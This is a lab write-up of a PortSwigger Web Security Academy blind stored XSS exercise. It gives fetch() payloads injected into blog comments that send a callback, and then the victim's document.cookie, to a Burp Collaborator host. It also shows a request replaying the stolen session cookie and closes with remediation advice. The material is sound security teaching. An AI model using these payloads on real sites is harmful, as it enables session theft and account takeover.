# Blind Stored XSS — OOB Detection and Cookie Exfiltration Using Burp Collaborator    
## 1. Vulnerability Overview

**Vulnerability Type:** Blind Stored Cross-Site Scripting (Blind XSS)  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Pending — Requires Burp Suite Professional for the official OOB-based testing workflow.

Blind Stored XSS occurs when an application stores attacker-controlled input and later renders it in another user's browser, allowing injected JavaScript to execute without providing the attacker with a directly observable result.

In this scenario:

1. An attacker submits a malicious comment.
2. The application stores the comment.
3. An administrator later views the affected content.
4. The administrator's browser processes the stored input.
5. Injected JavaScript executes in the administrator's browser.
6. The attacker cannot directly observe the execution through the normal application response.

This creates a visibility problem for the attacker.

Unlike a conventional Stored XSS demonstration, where an alert can be observed directly, Blind XSS requires an external communication channel to detect successful execution.

An Out-of-Band (OOB) interaction through Burp Collaborator can solve this problem.

The objective is to:

- Detect JavaScript execution through an external callback.
- Determine whether the browser can access session cookies.
- Demonstrate the potential for session impersonation in the authorized lab environment.

## 2. Source & Sink Identification

### Source

The source is the user-controlled blog comment functionality.

- Endpoint: `POST /post/comment`
- Parameter: `comment`
- Input: Blog comment content

The attacker can submit HTML and JavaScript through this parameter.

The application stores the submitted content, which is later retrieved and rendered when another user visits the affected blog post.

### Sink

The exact rendering location is not directly observable from the attacker's perspective.

However, the vulnerable sink is the browser-side processing of stored content where attacker-controlled input is interpreted as executable HTML or JavaScript.

The important distinction is that the attacker does not need to identify the exact JavaScript sink to perform initial black-box Blind XSS detection.

An OOB callback can establish that injected JavaScript executed in another browser.

## 3. Vulnerable Code Analysis

In this scenario, the application accepts and stores user-controlled comments.

The vulnerability occurs when the stored content is subsequently rendered in another user's browser without adequate output encoding or HTML sanitization.

The attacker's browser and the administrator's browser have different execution contexts.

For example:

- The attacker submits a malicious comment.
- The application stores the comment.
- The attacker receives the normal application response.
- The administrator later opens the affected blog post.
- The administrator's browser executes the injected JavaScript.

The attacker cannot automatically see the administrator's browser activity.

Therefore, the attacker needs a separate communication channel to receive evidence of execution.

This is where Out-of-Band Application Security Testing (OAST) becomes useful.

## 4. Proof of Concept (PoC)

### Step 1: Identify the Input Point

Identify the blog comment functionality and determine whether the application accepts attacker-controlled HTML.

The target parameter is:

`comment`

Because the execution context is not directly observable, testing should use an external callback rather than relying on a browser alert.

### Step 2: Generate a Burp Collaborator Domain

Using Burp Suite Professional:

1. Open the Collaborator tab.
2. Click **Copy to clipboard**.
3. Copy the generated unique Collaborator subdomain.

The generated domain acts as the external callback destination.

Each generated domain is unique, allowing incoming interactions to be associated with the relevant test.

### Step 3: Initial Blind XSS Detection

Replace `BURP-COLLABORATOR-SUBDOMAIN` with the generated Collaborator domain.

```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
    mode: 'no-cors'
});
</script>
```

Submit this payload through the blog comment functionality.

**What happens:**

1. The application stores the submitted comment.
2. The administrator eventually views the affected blog post.
3. The browser executes the injected JavaScript.
4. JavaScript initiates an external request to the Collaborator domain.
5. Burp Collaborator receives the interaction.

At this point, the attacker does not need to see the administrator's browser.

The incoming HTTP interaction provides evidence that the injected JavaScript executed and initiated an external request.

**Important:** An external HTTP interaction by itself does not always establish JavaScript execution. Correlate the callback with the injected JavaScript payload and its unique Collaborator domain.

### Step 4: Cookie Exfiltration

After establishing the OOB execution path, use the following payload to test whether JavaScript-accessible cookies can be transmitted.

```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
    method: 'POST',
    mode: 'no-cors',
    body: document.cookie
});
</script>
```

Replace the placeholder with the generated Collaborator domain.

Submit the payload as a stored comment.

When the administrator views the affected content:

1. The injected JavaScript executes in the administrator's browser.
2. `document.cookie` retrieves cookies accessible to JavaScript.
3. `fetch()` creates an HTTP POST request.
4. The cookie string is placed in the request body.
5. The browser sends the request to the Collaborator domain.

The attacker can then inspect the incoming HTTP interaction.

### Step 5: Retrieve the OOB Interaction

In Burp Suite Professional:

1. Open the Collaborator tab.
2. Click **Poll now**.
3. Locate the incoming HTTP interaction.
4. Open its details.
5. Inspect the HTTP request.
6. Examine the POST request body.

An example request body might look like:

```text
session=example-session-value
```

The actual value depends on the administrator's browser session.

**Evidence interpretation:**

- DNS interaction: Indicates a DNS lookup occurred.
- HTTP interaction: Indicates an HTTP request reached Collaborator.
- HTTP POST containing the expected cookie data: Provides stronger evidence that the injected JavaScript accessed and transmitted that data.

If no interaction appears, the payload may not have executed, the administrator may not have viewed the content, or an outbound security restriction may have blocked the callback.

### Step 6: Session Impersonation

If the captured cookie represents a valid authentication session, it may be possible to impersonate the victim.

In the authorized lab environment, replace your own session cookie with the captured session cookie.

Example request:

```http
GET /my-account HTTP/1.1
Host: YOUR-LAB-HOST
Cookie: session=CAPTURED-VICTIM-SESSION
```

If the session remains valid, the application may return the victim's account page.

This demonstrates the potential impact of the vulnerability.

**Note:** This step depends on successful cookie extraction, session validity, and the application's session management implementation.

## 5. Payload Breakdown

### Payload 1: Initial OOB Detection

```javascript
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
    mode: 'no-cors'
});
```

**`fetch()`**

A browser API used to initiate HTTP requests.

Here, it communicates with an external Collaborator domain instead of the original application.

**`mode: 'no-cors'`**

Allows a restricted cross-origin request without requiring the JavaScript to read the response.

The attacker only needs to receive an external interaction.

It does not bypass all browser security restrictions or CSP.

### Payload 2: Cookie Exfiltration

```javascript
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
    method: 'POST',
    mode: 'no-cors',
    body: document.cookie
});
```

**1. `method: 'POST'`**

Specifies that the browser should send an HTTP POST request.

POST allows the payload to transmit information through the request body.

**2. `mode: 'no-cors'`**

The attacker does not need to read the response from Collaborator.

The purpose is to transmit information through the external request.

**3. `body: document.cookie`**

This is the important part.

`document.cookie` returns cookies accessible to JavaScript on the current page.

Because the injected JavaScript executes in the administrator's browser, it attempts to access the administrator's JavaScript-accessible cookies.

For example:

```text
session=example-session-value
```

The returned string becomes the POST request body.

**Important limitation:** Cookies marked `HttpOnly` cannot be accessed through `document.cookie`. Therefore, this technique cannot directly extract HttpOnly session cookies.

## 6. Attack Flow

1. Attacker identifies a user-controlled comment input.
2. Attacker generates a unique Burp Collaborator domain.
3. Attacker injects an OOB JavaScript payload into the comment.
4. Application stores the malicious content.
5. Administrator visits the affected blog post.
6. Browser processes the stored comment.
7. Injected JavaScript executes in the administrator's browser.
8. Browser sends an external request to Collaborator.
9. Attacker polls Collaborator and observes the callback.
10. Attacker establishes evidence of Blind XSS execution.
11. Attacker submits a second payload to test cookie accessibility.
12. Browser transmits JavaScript-accessible cookie data through an HTTP POST request.
13. Attacker inspects the incoming request body.
14. If a valid session cookie is obtained, it may be used to demonstrate session impersonation in the lab.

## 7. Impact

Depending on the application's functionality, the affected user's privileges, and browser security controls, Blind Stored XSS may allow an attacker to:

- Execute arbitrary JavaScript in another user's browser.
- Perform actions on behalf of authenticated users.
- Access sensitive information exposed to JavaScript.
- Manipulate the application's interface.
- Deliver phishing content through a trusted application origin.
- Exfiltrate JavaScript-accessible session cookies.
- Potentially impersonate privileged users, including administrators.

The impact can be particularly serious when the affected user has administrative privileges.

However, successful session impersonation is not guaranteed. HttpOnly cookies, session expiration, session binding, and other security controls can limit the attack.

## 8. Remediation

### 1. Context-Aware Output Encoding

Encode untrusted user input according to the context in which it is rendered.

### 2. HTML Sanitization

If the application intentionally supports HTML in comments, use a trusted HTML sanitization library with a strict allowlist.

### 3. Avoid Unsafe DOM Manipulation

Prefer safe DOM APIs such as `textContent` when displaying untrusted content as plain text.

### 4. Content Security Policy (CSP)

Implement a strong CSP to restrict unauthorized script execution and external connections.

For example, a restrictive `connect-src` policy can limit where JavaScript can send requests.

CSP should be treated as an additional security layer, not a replacement for fixing the underlying XSS vulnerability.

### 5. HttpOnly Cookie Attribute

Set the `HttpOnly` attribute on authentication cookies.

Example:

```http
Set-Cookie: session=VALUE; HttpOnly; Secure; SameSite=Lax
```

This prevents JavaScript from directly reading the cookie through `document.cookie`.

### 6. Secure Session Management

Implement secure session handling, session rotation, expiration, and appropriate session invalidation mechanisms.

## 9. Key Learning Points

- Blind XSS is a scenario where injected JavaScript executes in a context that the attacker cannot directly observe.
- Blind Stored XSS is commonly tested through stored input points such as comments, feedback forms, and user profiles.
- An alert is not necessary to detect Blind XSS.
- OAST provides an external communication channel for receiving execution evidence.
- Burp Collaborator can capture DNS and HTTP interactions.
- A DNS or HTTP callback alone does not necessarily prove JavaScript execution.
- A callback containing expected data provides stronger evidence of successful execution and data transmission.
- `fetch()` can initiate external HTTP requests from a browser.
- `document.cookie` exposes only cookies accessible to JavaScript.
- HttpOnly cookies cannot be directly extracted through this technique.
- A captured valid session cookie may allow session impersonation, depending on the application's security controls.

**Final Takeaway:**

In conventional Stored XSS testing, the attacker may directly observe JavaScript execution. In Blind XSS, the attacker needs an external channel to detect execution occurring in another user's browser.

Understanding this difference is essential when testing real-world applications where administrators, support staff, or other privileged users interact with attacker-controlled content.
